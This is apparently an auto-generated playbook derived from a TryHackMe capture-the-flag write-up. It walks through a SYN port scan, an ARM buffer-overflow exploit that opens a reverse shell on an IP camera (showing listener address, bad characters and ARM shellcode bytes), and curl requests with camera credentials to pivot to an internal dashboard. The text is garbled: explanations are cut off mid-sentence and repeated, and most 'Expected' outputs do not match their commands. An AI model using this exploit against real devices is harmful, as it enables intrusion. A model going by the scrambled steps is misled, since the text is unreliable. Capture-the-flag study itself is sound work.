# Snowy ARMageddon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D52B243A74F87C9C`
> Repository: beta-j/TryHackMe-Rooms
> Original path: AoC 2023 - SideQuest 2 - Snowy ARMageddon.md
> Source: https://github.com/beta-j/TryHackMe-Rooms/blob/707f177b673d11324a9bc8e60c237284d4c428b1/AoC%202023%20-%20SideQuest%202%20-%20Snowy%20ARMageddon.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** AoC 2023 SideQuest 2 Snowy ARMageddon.md
**Difficulty:** 

## Description

TL;DR PROCEDURE Part 1 - Port Scanning and Enumeration Part 2 - Modifying Assembly Code and Obtaining Reverse Shell Part 3 - Pivoting with NoSQLi

## Concept

TL;DR PROCEDURE Part 1 - Port Scanning and Enumeration Part 2 - Modifying Assembly Code and Obtaining Reverse Shell Part 3 - Pivoting with NoSQLi

## Objective

Reproduce the documented solution for Snowy ARMageddon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 1 - Port Scanning and Enumeration
- Part 2 - Modifying Assembly Code and Obtaining Reverse Shell
- Part 2 - Modifying Assembly Code and Obtaining Reverse Shell (command 2)
- Part 2 - Modifying Assembly Code and Obtaining Reverse Shell (command 3)

## Tools

nmap, curl, netcat, python, strings, file

## Phases

### recon: Part 1 - Port Scanning and Enumeration

Start with a nmap scan with the -sS switch and go have a coffee while it runs. The -sS switch asks nmap to perform a SYN Stealth scan which is a relatively stealthy (remember that we are told that stealth is important in this challenge) and quick scan. A SYN Stealth scan never opens a full TCP connection and instead relies on sending SYN packets and waiting for a SYN/ACK or RST responses. From the scan results we can see four open ports: Port 22 for SHH Port 23 for Telnet Port 8080 (most probabl

```bash
# sudo nmap -sS -p1-65335 {target_ip}
```

**Expected:** Starting Nmap 7.60 ( https://nmap.org ) at 2024-01-15 09:02 GMT
Nmap scan report for ip-10-10-200-123.eu-west-1.compute.internal ({target_ip})
Host is up (0.00029s latency).

PORT      STATE SERVICE
22/tcp    open  ssh
23/tcp    open  telnet
8080/tcp  open  http-proxy
50628/tcp open  unknown
MAC Address: 02:5F:E1:66:EA:0B (Unknown)

### exploitation: Part 2 - Modifying Assembly Code and Obtaining Reverse Shell

Some Google searching for Trivision NC-227WF Exploit quickly leads us to the following article: (https://no-sec.net/arm-x-challenge-breaking-the-webs/) and just by looking at the title it is evident that we're dealing with an ARM processor architecture (and the ARMageddon in the challenge title is making more sense now). The article explains how a buffer overflow vulnerability in the Trivision camera firmware can be exploited to establish a reverse shell connection. It conveniently also provides

```python
HOST = '{target_ip}'
PORT = 50628
LHOST = [10,10,52,204]
LPORT = 4444
```

**Expected:** '\xf0\x10\xa0\xe3\x01\x14\xa0\xe1\x34\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x04\x10\x2d\xe5'

### exploitation: Part 2 - Modifying Assembly Code and Obtaining Reverse Shell (command 2)

Some Google searching for Trivision NC-227WF Exploit quickly leads us to the following article: (https://no-sec.net/arm-x-challenge-breaking-the-webs/) and just by looking at the title it is evident that we're dealing with an ARM processor architecture (and the ARMageddon in the challenge title is making more sense now). The article explains how a buffer overflow vulnerability in the Trivision camera firmware can be exploited to establish a reverse shell connection. It conveniently also provides

```python
BADCHARS = b'\x00\x09\x0a\x0d\x20\x23\x26'  # Equivalent to decimal values: 0, 9, 10, 13, 32, 35 and 38
```

**Expected:** '\xf0\x10\xa0\xe3\x01\x14\xa0\xe1\x34\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x04\x10\x2d\xe5'

### exploitation: Part 2 - Modifying Assembly Code and Obtaining Reverse Shell (command 3)

Some Google searching for Trivision NC-227WF Exploit quickly leads us to the following article: (https://no-sec.net/arm-x-challenge-breaking-the-webs/) and just by looking at the title it is evident that we're dealing with an ARM processor architecture (and the ARMageddon in the challenge title is making more sense now). The article explains how a buffer overflow vulnerability in the Trivision camera firmware can be exploited to establish a reverse shell connection. It conveniently also provides

```python
s = remote('{target_ip}', 50628)
```

**Expected:** '\xf0\x10\xa0\xe3\x01\x14\xa0\xe1\x34\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x01\x14\xa0\xe1\x08\x10\x81\xe2\x02\x10\x81\xe2\x04\x10\x2d\xe5'

### lateral_movement: Part 3 - Pivoting with NoSQLi

Now that we are on the inside of the network (running off the IP Camera's firmware), it's worth trying to see whether the "internal-only web application" is now accessible to us: We are served a page saying that the server is expecting us to supply credentials to access it, so perhaps we can try passing the credentials we just retrieved for the camera dashboard: From this output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name

```bash
curl -s http://{target_ip}:8080

401 Unauthorized
curl
Unauthorized
This server could not verify that you
are authorized to access the document
requested.  Either you supplied the wrong
credentials (e.g., bad password), or your
browser doesn't understand how to supply
the credentials required.

Apache/2.4.57 (Debian) Server at {target_ip} Port 8080
```

**Expected:** output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name and entering curl http://10.

### lateral_movement: Part 3 - Pivoting with NoSQLi (command 2)

Now that we are on the inside of the network (running off the IP Camera's firmware), it's worth trying to see whether the "internal-only web application" is now accessible to us: We are served a page saying that the server is expecting us to supply credentials to access it, so perhaps we can try passing the credentials we just retrieved for the camera dashboard: From this output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name

```bash
curl -u 'admin:Y3n' -s http://{target_ip}:8080/

Warning:  Undefined array key "user" in /var/www/html/index.php on line 19

  
  
  
  TryHackMe | Cyber Police Dashboard
```

**Expected:** output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name and entering curl http://10.

### lateral_movement: Part 3 - Pivoting with NoSQLi (command 3)

Now that we are on the inside of the network (running off the IP Camera's firmware), it's worth trying to see whether the "internal-only web application" is now accessible to us: We are served a page saying that the server is expecting us to supply credentials to access it, so perhaps we can try passing the credentials we just retrieved for the camera dashboard: From this output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name

```bash
curl -u 'admin:Y3d=admin' -s http://{target_ip}:8080 -L

  
  
  
  TryHackMe
  

...
...

      
        
          
            Username
            
              Password
            
              
            
          

          
            Sign in
          
        

        
              
...
...
```

**Expected:** output we can tell that the site is expecting us to pass a username and password and just by trying the most common page name and entering curl http://10.

## Source

- Repository: `beta-j/TryHackMe-Rooms`
- Path: `AoC 2023 - SideQuest 2 - Snowy ARMageddon.md`
- Commit: `707f177b673d11324a9bc8e60c237284d4c428b1`
- URL: https://github.com/beta-j/TryHackMe-Rooms/blob/707f177b673d11324a9bc8e60c237284d4c428b1/AoC%202023%20-%20SideQuest%202%20-%20Snowy%20ARMageddon.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
